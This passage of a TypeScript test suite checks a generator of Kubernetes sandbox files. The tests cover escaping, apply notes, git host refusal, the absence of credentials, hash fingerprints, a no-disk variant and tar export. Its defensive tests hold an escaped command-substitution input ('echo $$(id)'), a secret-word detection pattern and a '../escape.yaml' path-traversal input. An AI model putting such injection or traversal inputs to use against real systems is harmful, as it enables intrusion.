      text.replace(/\$\$|\$\(([^)]*)\)/g, (all, name?: string) => (all === "$$" ? "$" : name !== undefined && name in vars ? vars[name]! : all));
    for (const typed of ["echo $$(id) $(APP_MODE)", "$$", "a$", "$$$", "$HOME $$HOME", "$(A)$$(B)", "${X}", "cost: 5$"]) {
      expect(kubernetes(literalEnvValue(typed), { APP_MODE: "development", A: "1", B: "2" })).toBe(typed);
    }
  });

  it("holds no placeholder but the platform's own, in the scripts too", () => {
    const found = new Set(generate().files.flatMap((file) => [...file.content.matchAll(/\{[a-z_]+(?::[a-z0-9_-]+)*\}/g)].map((match) => match[0])));
    expect([...found].sort()).toEqual(["{name:git_gateway}", "{name:sandbox_pool}"]);
  });

  it("writes notes that put the snapshot after the build, name every file once, and say where the git key is and who gets it", () => {
    const set = generate();
    const notes = linesOf(set, "apply-notes.md")!;
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      expect(notes.split(`stacks/example/${file.path.slice("acme-web/".length)}`)).toHaveLength(2);
    }
    const at = (text: string): number => {
      expect(notes).toContain(text);
      return notes.indexOf(text);
    };
    expect(at("has finished, and read its log")).toBeLessThan(at("VolumeSnapshot.acme-web"));
    // every environment adds its own snapshot to the cluster's rule, by name: it is no step for the cluster's first one only
    expect(at("by its exact name and not as a pattern: `acme-web-golden-snap-v1`")).toBeGreaterThan(at("## Add and apply, in this order"));
    expect(notes).toContain("Without it this environment's sandboxes cannot start.");
    expect(notes).toContain("Nothing here opens a port, adds a network rule or lists a site.");
    expect(notes).toContain("- The sandboxes: `example.com/egress: ws`, port 3130 of the gatekeeper. They reach the package sites");
    expect(notes).toContain("- The builder: `example.com/egress: bake`, port 3134.");
    expect(notes).toContain("Ruby, Rust and Python packages");
    expect(linesOf(generate({ network: "none" }), "apply-notes.md")).toContain("- The sandboxes: `example.com/egress: git`, port 3131 of the gatekeeper, which lets nothing through.");
    // whose environment it is, what its disk holds, and what each sandbox clones itself
    expect(notes).toContain(`Claw org \`${TEST_CLAW_ORG}\`. Every sandbox of this environment can read the code of these repositories`);
    expect(at("- git.example.net/acme/web, branch `main`\n- github.com/acme-org/shared-lib, branch `release/1.x`\n")).toBeLessThan(at("## Add and apply, in this order"));
    // what its sandboxes may do with a repository is not in the files: an approved change can switch it later
    expect(notes).not.toMatch(/read and write|read only|can push/i);
    expect(at("On the disk, cloned by the builder, with their npm packages installed:\n\n- github.com/acme-org/shared-lib, in `shared`")).toBeLessThan(at("## Add and apply, in this order"));
    expect(notes).toContain("Each sandbox clones these when it starts, through the git gateway, which holds the organization's own login; no package is installed for them in advance:\n\n- git.example.net/acme/web, in `web`: it is on git.example.net, not on GitHub");
    expect(notes).toContain("`clone` runs first and is the only one with git.");
    expect(notes).not.toMatch(/build note|verb `get` on `jobs`|Once per cluster/i);
  });

  it("refuses a repository on a git host the gateway does not serve", () => {
    expect(() => generate({ repos: [{ url: "https://gitlab.example.org/acme/web.git", branch: "main", access: "r" }] })).toThrow("the git gateway does not serve gitlab.example.org");
  });

  it("names nothing to sign in with in any file: no Secret, no ssh, no key, no token, no private key", () => {
    // the only places these words may stand, each a fixed text of the generator and none a login
    const allowed = [
      // the pod field that keeps the cluster's own login out of a pod
      /automountServiceAccountToken: false/g,
      // a sandbox's git sends these address forms to the gateway (gitAddressStarts)
      /GIT_CONFIG_KEY_\d+/g,
      /ssh:\/\/git@github\.com\//g,
      /ssh:\/\/git@ssh\.git\.example\.net\//g,
      // a YAML list item of a ConfigMap, a CA and a toleration: the field is named "key"
      /^\s*- key: (?:prebake\.sh|ca\.crt|workload)$/gm,
      /^\s*key: ca\.crt$/gm,
      // the build step refuses a disk with an .ssh folder or a key file on it
      /an \.ssh folder is on this disk/g,
      /a key file is on this disk/g,
      // the boot script's own note: a sandbox's git goes through the gateway
      /no key in this sandbox/g,
      /\$WORKSPACE\/\.ssh/g,
    ];
    for (const visibility of [TEST_VISIBILITY, new Map([["github.com/acme-org/shared-lib", "private"]])] as RepoVisibility[]) {
      for (const network of ["package-sites", "none"] as const) {
        const set = generate({ network }, visibility);
        for (const file of set.files) {
          const rest = allowed.reduce((text, pattern) => text.replace(pattern, ""), file.content);
          expect(rest.match(/secret|ssh|\bkey|token|BEGIN/gi) ?? [], file.path).toEqual([]);
        }
      }
    }
  });
});

const BEFORE_THE_CHOICE = {
  base: {
    fingerprint: "351207ffbe24903500183853757cfb2eab45f235a38a745ad1dd98f4348c93f8",
    files: [
      ["acme-web/apply-notes.md", "47fe37c241a48f1e6be832a9a8e397ed39bb38e30bf1fc5e2856351bc002ac46"],
      ["acme-web/k8s/bake/sandboxes/PersistentVolumeClaim.acme-web-golden-pvc.yaml", "45b61d2162c650c8dc315fade9cb3a14d2cbc13d9aac6f53183998364c8a6976"],
      ["acme-web/k8s/bake/sandboxes/Job.acme-web-golden-builder.yaml", "91d31888a8cf173d8d6d2b4a70603c90c0228e3d6a35f2c0a31056485d0315a9"],
      ["acme-web/k8s/golden/sandboxes/VolumeSnapshot.acme-web-golden-snap-v1.yaml", "368629432657d7406499af32dbfbe0642d191b392ff484ef1f88677ecdc3ca2d"],
      ["acme-web/k8s/golden/sandboxes/ConfigMap.prebake-acme-web.yaml", "b3e244c129f45e4806df91bc6ea971830d5d23bdc822df077bb64fbd2a65f5c8"],
      ["acme-web/k8s/golden/sandboxes/SandboxTemplate.acme-web-workspace-template.yaml", "9d1823470c990dfe974703186e378f09769fef8fa647e56329ea1b39057d3ed6"],
      ["acme-web/k8s/golden/sandboxes/SandboxWarmPool.acme-web-warmpool.yaml", "fee15095ba3b92ad27cd141a7fa7f56bd2bda6d8fb729ff21704b025db6fba84"],
    ],
  },
  publicMainExtra: {
    fingerprint: "862d6d4ca339ad71b02ce8b7edc031b95fc0b15f5952e94858e31c04f136e0c3",
    files: [
      ["acme-web/apply-notes.md", "bb3666609aaceb1400faa7219edf4d0f4539a53c00792b12b569c42951cb7633"],
      ["acme-web/k8s/bake/sandboxes/PersistentVolumeClaim.acme-web-golden-pvc.yaml", "b394f8cfaae2981368b2ec30e9af9f8cf270d118178ce2f42470a32b963f85b6"],
      ["acme-web/k8s/bake/sandboxes/Job.acme-web-golden-builder.yaml", "9284b50bd9b1ff6c10c5fc8e0995a5bef7c617541b40be4f97fad390e314aae1"],
      ["acme-web/k8s/golden/sandboxes/VolumeSnapshot.acme-web-golden-snap-v1.yaml", "0b37386fde0ba8b91cbac8aeaf00c570c660f441ce49b87da2d47755975382bc"],
      ["acme-web/k8s/golden/sandboxes/ConfigMap.prebake-acme-web.yaml", "e09aa3d5455fd43ebd37d2ed597310ae6863a5536ea808cc8a5a1813cc87d52a"],
      ["acme-web/k8s/golden/sandboxes/SandboxTemplate.acme-web-workspace-template.yaml", "a097d99cd363f052322acaafdf2d06c2376c5c1c2667ee310fdf29ca9b1b4906"],
      ["acme-web/k8s/golden/sandboxes/SandboxWarmPool.acme-web-warmpool.yaml", "0e102b2c1bcc574b2d5d839d85c95901427424b39928342bf2e129b8e6d18c39"],
    ],
  },
  emptyDisk: {
    fingerprint: "66f4e59f4223d15c76a528bdc3d8cb5f30738d5106aa44cf4a391921dc5a02fb",
    files: [
      ["acme-web/apply-notes.md", "d4db8f33a00239adf1c13cf25461f695aab75ae0c3466857b8210e0e2bbb29d5"],
      ["acme-web/k8s/bake/sandboxes/PersistentVolumeClaim.acme-web-golden-pvc.yaml", "208398be3655ee4bbbbf15c672ee4feea50c23e5a3189e51bb149e4505a122c0"],
      ["acme-web/k8s/bake/sandboxes/Job.acme-web-golden-builder.yaml", "7de509c7f7302b73ff5e7ee4d925492ed6b3037792f3cb3d7dffef368e3b0858"],
      ["acme-web/k8s/golden/sandboxes/VolumeSnapshot.acme-web-golden-snap-v1.yaml", "1702958a1889b9a705e624938fa35fc8e0e167b7c04cdc930c562c69eb70e002"],
      ["acme-web/k8s/golden/sandboxes/ConfigMap.prebake-acme-web.yaml", "119a9739671797719a456a7decdd66bc3077d728a295bc60a695b5da0b17df9c"],
      ["acme-web/k8s/golden/sandboxes/SandboxTemplate.acme-web-workspace-template.yaml", "eeac6c15e17a03f879787d09ac221518cdd6c794d225fbf06128a8d4ba446061"],
      ["acme-web/k8s/golden/sandboxes/SandboxWarmPool.acme-web-warmpool.yaml", "5b02ac17cf584ec396dd93f7c2ea99e81e89b72b6d552869426ec6ed4960e4e1"],
    ],
  },
};

describe("generated files with and without a pre-built disk", () => {
  const sums = (set: ReturnType<typeof generate>) => ({ fingerprint: set.fingerprint, files: set.files.map((file) => [file.path, file.sha256]) });
  const noDisk = (overrides = {}, visibility: RepoVisibility = TEST_VISIBILITY) =>
    generateEnvironmentFiles({ settings: noDiskSettings(overrides), lists: TEST_LISTS, cluster: TEST_CLUSTER, visibility, requestId: "req-1" });
  const NO_DISK_FILES = [
    "acme-web/apply-notes.md",
    "acme-web/k8s/golden/sandboxes/ConfigMap.prebake-acme-web.yaml",
    "acme-web/k8s/golden/sandboxes/SandboxTemplate.acme-web-workspace-template.yaml",
    "acme-web/k8s/golden/sandboxes/SandboxWarmPool.acme-web-warmpool.yaml",
  ];

  it("with a disk, gives byte for byte the files it gave before there was a choice", () => {
    // recorded from the generator before prebuildDisk was added, for the same settings with no such field
    expect(sums(generate())).toEqual(BEFORE_THE_CHOICE.base);
    expect(sums(generate({ ...PUBLIC_MAIN, extraBuildCommands: "npm run build" }))).toEqual(BEFORE_THE_CHOICE.publicMainExtra);
    expect(sums(generate({}, new Map([["github.com/acme-org/shared-lib", "private"]])))).toEqual(BEFORE_THE_CHOICE.emptyDisk);
  });

  it("with none, gives exactly four files: no disk, no builder, no snapshot, and a template with no disk", () => {
    const set = noDisk();
    expect(set.files.map((file) => file.path)).toEqual(NO_DISK_FILES);
    expect(set.offDisk).toEqual([]);
    const text = set.files.map((file) => file.content).join("\n");
    for (const word of ["PersistentVolumeClaim", "kind: Job", "VolumeSnapshot", "volumeClaimTemplates", "golden-pvc", "golden-builder", "golden-snap", "60Gi", "BUILD_REPOS", "persistentVolumeClaim"]) {
      expect(text, word).not.toContain(word);
    }
    expect(generatedObjects(set).map(({ object }) => object["kind"])).toEqual(["ConfigMap", "SandboxTemplate", "SandboxWarmPool"]);
    const template = objectOf(set, "SandboxTemplate");
    expect(template.spec).not.toHaveProperty("volumeClaimTemplates");
    const pod = template.spec.podTemplate.spec;
    expect(pod.volumes.map((volume: Json) => volume.name)).toEqual(["prebake", "git-gateway-ca"]);
    expect(pod.containers[0].volumeMounts).toEqual([
      { name: "prebake", mountPath: "/etc/sandbox", readOnly: true },
      { name: "git-gateway-ca", mountPath: "/etc/git-gateway-ca", readOnly: true },
    ]);
  });

  it("with none, the template is the one with a disk, less its disk: same security, network, ports, boot script and warm pool", () => {
    const withDisk = objectOf(generate(), "SandboxTemplate");
    const without = objectOf(noDisk(), "SandboxTemplate");
    const { volumeClaimTemplates: _claim, ...diskSpec } = withDisk.spec;
    const { volumeMounts: diskMounts, ...diskContainer } = diskSpec.podTemplate.spec.containers[0];
    const { volumeMounts: mounts, ...container } = without.spec.podTemplate.spec.containers[0];
    expect(container).toEqual(diskContainer);
    expect(mounts).toEqual(diskMounts.filter((mount: Json) => mount.name !== "workspace"));
    expect({ ...without.spec.podTemplate.spec, containers: [] }).toEqual({ ...diskSpec.podTemplate.spec, containers: [] });
    expect({ ...without.spec, podTemplate: null }).toEqual({ ...diskSpec, podTemplate: null });
    expect(without.spec.podTemplate.metadata).toEqual(diskSpec.podTemplate.metadata);
    const pod = without.spec.podTemplate.spec;
    expect([pod.runtimeClassName, pod.automountServiceAccountToken, pod.dnsPolicy, without.spec.envVarsInjectionPolicy]).toEqual(["sandbox-vm", false, "None", "Disallowed"]);
    expect(container.securityContext).toMatchObject({ privileged: false, runAsNonRoot: true, seccompProfile: { type: "RuntimeDefault" } });
    expect(container.ports.map((port: Json) => port.containerPort)).toEqual([8888, 3000, 4000]);
    expect(objectOf(noDisk(), "ConfigMap").data).toEqual(objectOf(generate(), "ConfigMap").data);
    expect(objectOf(noDisk(), "SandboxWarmPool").spec).toEqual(objectOf(generate(), "SandboxWarmPool").spec);
  });

  it("with none, is made whatever GitHub says, takes install steps for any repository, and has its own fingerprint", () => {
    const steps = [{ type: "install" as const, packages: [".", "../shared"] }];
    expect(noDisk({ steps }, new Map()).files.map((file) => file.path)).toEqual(NO_DISK_FILES);
    expect(noDisk({}, new Map()).fingerprint).toBe(noDisk({}, new Map([["github.com/acme-org/shared-lib", "private"]])).fingerprint);
    expect(noDisk().fingerprint).not.toBe(generate().fingerprint);
    // nothing is on a disk, so even when no repository is public it is not the disk-with-nothing set
    expect(noDisk().fingerprint).not.toBe(generate({}, new Map([["github.com/acme-org/shared-lib", "private"]])).fingerprint);
    expect(noDisk({ prebuildDisk: false }).files).toEqual(noDisk().files);
    expect(() => generate({ steps }, new Map())).toThrow(GenerationRefused);
  });

  it("with none, refuses a disk size or extra build commands", () => {
    for (const odd of [{ diskSize: "60Gi" }, { extraBuildCommands: "npm run build" }]) {
      expect(() => noDisk(odd)).toThrow("only a request that pre-builds a disk has them");
    }
  });

  it("with none, writes notes that say what to apply, that each sandbox clones every repository through the git gateway, and that it takes no disk of the quota", () => {
    const notes = linesOf(noDisk(), "apply-notes.md")!;
    for (const file of NO_DISK_FILES.slice(1)) expect(notes).toContain(`stacks/example/k8s/${file.slice("acme-web/k8s/".length)}`);
    expect(notes).toContain("clones every repository on the list when it starts, through the git gateway");
    expect(notes).toContain("install steps too, run in the sandbox after that clone");
    expect(notes).toContain("It uses no disk at all, so it takes nothing of the namespace's quota on disks");
    expect(notes).toContain("no builder, no snapshot, and no disk for its sandboxes");
    expect(notes).not.toMatch(/Job|VolumeSnapshot|golden-|bake\//);
    expect(notes).toContain("- The sandboxes: `example.com/egress: ws`, port 3130");
  });
});

describe("the download", () => {
  it("is a tar file that holds every file, byte for byte", () => {
    const set = generate();
    const archive = tarArchive(set.files, new Date("2026-12-14T00:00:00Z"));
    expect(archive.length % 512).toBe(0);
    let offset = 0;
    const read: Array<{ path: string; content: string }> = [];
    while (archive[offset] !== 0) {
      const header = archive.subarray(offset, offset + 512);
      const text = (from: number, length: number) => header.subarray(from, from + length).toString("utf8").replace(/\0.*$/, "");
      const size = parseInt(text(124, 12), 8);
      const stored = parseInt(text(148, 8), 8);
      const blank = Buffer.from(header);
      blank.fill(" ", 148, 156);
      expect(blank.reduce((sum, byte) => sum + byte, 0)).toBe(stored);
      expect(text(257, 5)).toBe("ustar");
      read.push({ path: `${text(345, 155)}/${text(0, 100)}`, content: archive.subarray(offset + 512, offset + 512 + size).toString("utf8") });
      offset += 512 + Math.ceil(size / 512) * 512;
    }
    expect(read).toEqual(set.files.map((file) => ({ path: file.path, content: file.content })));
    expect(tarArchive(set.files, new Date("2026-12-14T00:00:00Z")).equals(archive)).toBe(true);
    expect(() => tarArchive([{ path: "../escape.yaml", content: "" }], new Date(0))).toThrow();
  });
});
